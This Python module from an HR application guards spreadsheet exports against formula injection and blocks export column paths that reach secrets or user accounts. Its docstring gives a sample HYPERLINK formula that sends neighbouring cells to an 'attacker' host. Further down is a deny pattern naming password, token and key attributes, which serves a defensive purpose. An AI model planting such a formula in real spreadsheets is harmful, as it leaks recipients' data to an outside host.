"""
Spreadsheet export safety helpers.

Excel and LibreOffice Calc evaluate any cell whose text begins with certain
characters, so a value carried through from user-entered data -- an employee
name, a leave description, a candidate's note -- can execute when the file is
opened. ``=HYPERLINK("http://attacker/?d="&A1, "x")`` will happily exfiltrate
neighbouring cells to a remote host, and the recipient of an HR export is
exactly the sort of person whose spreadsheet is worth reading.

This lives outside any one app because the codebase has four separate
spreadsheet writers (report/export.py, horilla_views/cbv_methods.py,
horilla_views/views.py, base/methods.py) and only the first one guarded its
cells. Rather than let each grow its own copy, they share this.
"""

from __future__ import annotations

import re
from typing import Any

# A leading tab or carriage return can shift the payload past a naive check
# that only looks at the first character, so they are triggers too.
FORMULA_TRIGGERS: tuple[str, ...] = ("=", "+", "-", "@", "\t", "\r", "\n")

# U+2212 MINUS SIGN and the unicode dashes render like an ASCII hyphen but
# sit outside the tuple above; some importers normalize them before
# evaluating, so treat them as triggers as well.
UNICODE_MINUS_TRIGGERS: tuple[str, ...] = ("−", "–", "—")


def neutralize_formula(text: str) -> str:
    """Return ``text`` with a leading apostrophe when it could be a formula.

    The apostrophe forces literal text and is not itself displayed by the
    spreadsheet. Non-string and empty values are returned untouched.
    """
    if not isinstance(text, str) or not text:
        return text
    if text.startswith(FORMULA_TRIGGERS) or text.startswith(UNICODE_MINUS_TRIGGERS):
        return "'" + text
    return text


def safe_cell(value: Any) -> Any:
    """Guard a cell value, leaving real non-text types alone.

    Numbers, dates and booleans cannot carry a formula, and coercing them to
    text would lose their cell type (and any number formatting applied to the
    column), so they pass through unchanged.
    """
    if value is None:
        return ""
    if isinstance(value, bool) or isinstance(value, (int, float)):
        return value
    if isinstance(value, str):
        return neutralize_formula(value)
    return neutralize_formula(str(value))


# A signed number, with its thousands separators, unit and change in percent
# ("-5", "+12.5%", "-1.0 pp", "+40 (+12.5%)"), or a dash that stands for "no
# value": nothing in it can be evaluated.
_PLAIN_NUMBER = re.compile(
    r"^(?:[+−-]?\d[\d,]*(?:\.\d+)?(?: ?(?:%|pp))?(?: \([+-]?\d+(?:\.\d+)?%\))?|[-–—])\Z"
)


def safe_text_cell(value: Any) -> Any:
    """Guard ``value`` when it is text, and leave every other type alone.

    Text that is just a plain number such as "-5" is a literal in a string cell
    and stays as it is.
    """
    if isinstance(value, str) and not _PLAIN_NUMBER.match(value):
        return neutralize_formula(value)
    return value


def safe_frame(frame):
    """A copy of a pandas DataFrame with every text cell guarded.

    Only text is touched: numbers, dates, booleans and missing values keep their
    type, so negative numbers stay numbers. A text cell that is just a plain
    number such as "-5" is a literal in a string cell and stays as it is.
    """

    if frame is None or not hasattr(frame, "columns"):
        return frame
    import pandas as pd

    frame = frame.copy()
    for position, dtype in enumerate(frame.dtypes):
        if dtype == object or pd.api.types.is_string_dtype(dtype):
            frame.isetitem(position, frame.iloc[:, position].map(safe_text_cell))
    return frame


# ---------------------------------------------------------------------------
# Column paths
# ---------------------------------------------------------------------------
#
# Export columns are field paths sent by the browser (``employee_id__badge_id``).
# A path is walked as attributes, so it may also name a method or property: the
# full field-path validator in horilla.field_paths is too strict to apply as-is.
# These rules are the export's share of it: whatever route a path takes, it
# never names a secret-like attribute, never enters a credential-bearing model
# and never reads into a user account.

EXPORT_MAX_DEPTH = 6
EXPORT_MAX_LENGTH = 200

# Models in horilla.field_paths.DENIED_MODELS that the export still serves,
# because it gates them itself: bank details are read only by holders of
# employee.view_employeebankdetails (see horilla_views.views._EXPORT_SENSITIVE_PARTS
# and the row permission check).
EXPORT_PERMISSION_GATED_MODELS = frozenset({"employee.employeebankdetails"})


def _export_denied_label(label: str) -> bool:
    from horilla.field_paths import DENIED_MODELS

    return label in DENIED_MODELS and label not in EXPORT_PERMISSION_GATED_MODELS


# The one attribute an export may read on a user account: the employee it
# belongs to (``created_by__employee_get`` shows the creator's name).
USER_EXPORT_PARTS = frozenset({"employee_get"})

# horilla.field_paths.SECRET_PART plus the "refresh" of OAuth refresh tokens.
EXPORT_SECRET_PART = re.compile(
    r"(pass(word|wd)?|secret|token|refresh|api_?key|private_?key|credential|"
    r"otp|salt|hash|session|signature)",
    re.IGNORECASE,
)


def export_model_denied(model) -> bool:
    """True when rows of ``model`` may never be exported generically."""
    from django.contrib.auth import get_user_model

    if model is None:
        return False
    return _export_denied_label(model._meta.label_lower) or model is get_user_model()


def export_part_secret(part: str) -> bool:
    """True when one path segment is private, looks like a secret or names the
    author of an anonymous note."""
    from horilla.field_paths import ANONYMOUS_PARTS

    return (
        not part
        or part.startswith("_")
        or part in ANONYMOUS_PARTS
        or bool(EXPORT_SECRET_PART.search(part))
    )


def export_column_allowed(model, path) -> bool:
    """Whether the export column ``path`` may be read from rows of ``model``.

    Refused when any segment is private or secret-like, the path is too long,
    or a hop that can be resolved from the model's fields enters a credential
    model or goes on into a user account (ending *on* a user, which shows the
    user's name, is fine, and so is going on to the user's employee).
    """
    from django.contrib.auth import get_user_model
    from django.core.exceptions import FieldDoesNotExist

    if not isinstance(path, str) or not path or len(path) > EXPORT_MAX_LENGTH:
        return False
    parts = path.split("__")
    if len(parts) > EXPORT_MAX_DEPTH:
        return False
    if any(export_part_secret(part) for part in parts):
        return False
    user_model = get_user_model()
    current = model
    for index, part in enumerate(parts):
        if current is None:
            # A method or a plain value: what it returns is checked as the
            # export walks it (see export_value_allowed).
            break
        if index > 0 and current is user_model:
            if part not in USER_EXPORT_PARTS:
                return False
        try:
            field = current._meta.get_field(part)
        except FieldDoesNotExist:
            current = None
            continue
        if not field.is_relation:
            current = None
            continue
        related = field.related_model
        if related is None or isinstance(related, str):
            current = None
            continue
        if _export_denied_label(related._meta.label_lower):
            return False
        current = related
    return True


def export_value_allowed(value, part) -> bool:
    """Whether the export may read ``part`` of ``value`` while walking a path.

    The runtime half of export_column_allowed: a method or property can hand back
    a credential row or a user account that the field walk could not foresee.
    """
    from django.contrib.auth import get_user_model

    meta = getattr(value, "_meta", None)
    if meta is None or not hasattr(meta, "label_lower"):
        return True
    if isinstance(value, get_user_model()):
        return part in USER_EXPORT_PARTS
    return not export_model_denied(type(value))
